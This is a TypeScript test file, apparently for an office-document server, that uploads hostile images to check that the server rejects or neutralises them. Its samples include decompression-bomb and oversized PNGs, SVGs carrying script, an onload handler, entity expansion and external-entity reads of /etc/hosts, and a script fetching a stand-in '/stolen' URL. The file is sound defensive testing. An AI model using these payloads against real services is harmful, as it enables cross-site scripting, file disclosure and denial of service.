import { Buffer } from 'node:buffer'
import { crc32, deflateSync } from 'node:zlib'
import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import { isRefusal } from '@office/core'
import { fileWorkers } from '@office/server'
import { company, idIn, type Company } from '../server/test-office.ts'
import { bytesAt, sends } from './marked-files.ts'
import { fontFolder, realOffice, type RealOffice } from './office-with-real-files.ts'

const chunk = (kind: string, data: Uint8Array): Buffer => {
  const body = Buffer.concat([Buffer.from(kind), data]),
    out = Buffer.alloc(body.length + 8)
  out.writeUInt32BE(data.length, 0)
  body.copy(out, 4)
  out.writeUInt32BE(crc32(body), body.length + 4)
  return out
}
const png = (width: number, height: number, inside: Uint8Array): Uint8Array => {
  const head = Buffer.alloc(13)
  head.writeUInt32BE(width, 0)
  head.writeUInt32BE(height, 4)
  head.set([8, 2, 0, 0, 0], 8)
  return Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    chunk('IHDR', head),
    chunk('IDAT', deflateSync(inside)),
    chunk('IEND', new Uint8Array()),
  ])
}
const script = '<script>fetch("http://127.0.0.1:1/stolen")</script>',
  says = (text: string): Uint8Array => new TextEncoder().encode(text)
const pictures: readonly (readonly [string, string, Uint8Array])[] = [
  ['a PNG that says it is 50,000 by 50,000', 'a.png', png(50_000, 50_000, new Uint8Array(10))],
  ['a PNG of 2,000,000,000 in each direction', 'a.png', png(2_000_000_000, 2_000_000_000, new Uint8Array(10))],
  ['a PNG that unpacks to 300 MB', 'a.png', png(2, 2, new Uint8Array(300_000_000))],
  ['a PNG without a size', 'a.png', png(0, 0, new Uint8Array(1))],
  [
    'an SVG with a script',
    'a.svg',
    says(
      `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)" width="10" height="10">${script}<image href="file:///etc/hosts" width="10" height="10"/></svg>`,
    ),
  ],
  [
    'an SVG with words that stand for words',
    'a.svg',
    says(
      `<!DOCTYPE svg [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY x SYSTEM "file:///etc/hosts">]><svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><text>&b;&x;</text></svg>`,
    ),
  ],
  ['a page with a script that says it is a picture', 'a.png', says(`<html>${script}</html>`)],
  ['a JPEG cut after its first bytes', 'a.jpg', new Uint8Array([0xff, 0xd8, 0xff, 0xe0, 0, 16])],
]
describe('pictures made to break something', () => {
  const told: unknown[] = []
  let its: RealOffice, acme: Company
  beforeAll(async () => {
    its = await realOffice({
      workshop: fileWorkers(
        fontFolder,
        (error) => {
          told.push(error)
        },
        { secondsToStart: 300 },
      ),
    })
    acme = await company(its.office, 'acme')
  }, 60_000)
  afterAll(async () => {
    await its.close()
  })
  it.each(pictures)(
    'V11 refuses %s, or shows the file without it, and gives no script to a browser',
    async (_name, file, bytes) => {
      its.clock.passes(61_000)
      const { boss } = acme,
        id = idIn(await boss.do('create', { type: 'deck', title: 'Deck' })),
        upload = await sends(boss, file, bytes),
        started = performance.now()
      await boss.edit(id, [{ edit: 'addSlide', layout: 'Title Only', where: 'end', title: 'One' }])
      const added = await boss.tryEdit(id, [
        { edit: 'addPicture', at: 'Slide 1', upload, description: 'Odd', position: { x: 60, y: 60, width: 120 } },
      ])
      if (isRefusal(added)) expect(added.refused).toMatch(/^(invalid|unsupported|too_large)$/)
      for (const reply of [
        await boss.send('fetch', { id, what: 'picture', place: 'Slide 1' }),
        await boss.send('download', { id, format: 'pdf' }),
      ])
        if (isRefusal(reply)) expect(reply.refused).toMatch(/^(invalid|unsupported|too_large)$/)
      const shown = await boss.do('download', { id, format: 'office' }),
        source = await fetch(`${its.origin}/v1/sources/${upload}`, { headers: boss.shows })
      expect((await bytesAt(shown)).length).toBeGreaterThan(1_000)
      expect([source.headers.get('x-content-type-options'), source.headers.get('content-security-policy')]).toEqual([
        'nosniff',
        expect.stringContaining('sandbox'),
      ])
      expect(performance.now() - started).toBeLessThan(60_000)
      expect([...its.noted, ...told]).toEqual([])
    },
    120_000,
  )
})
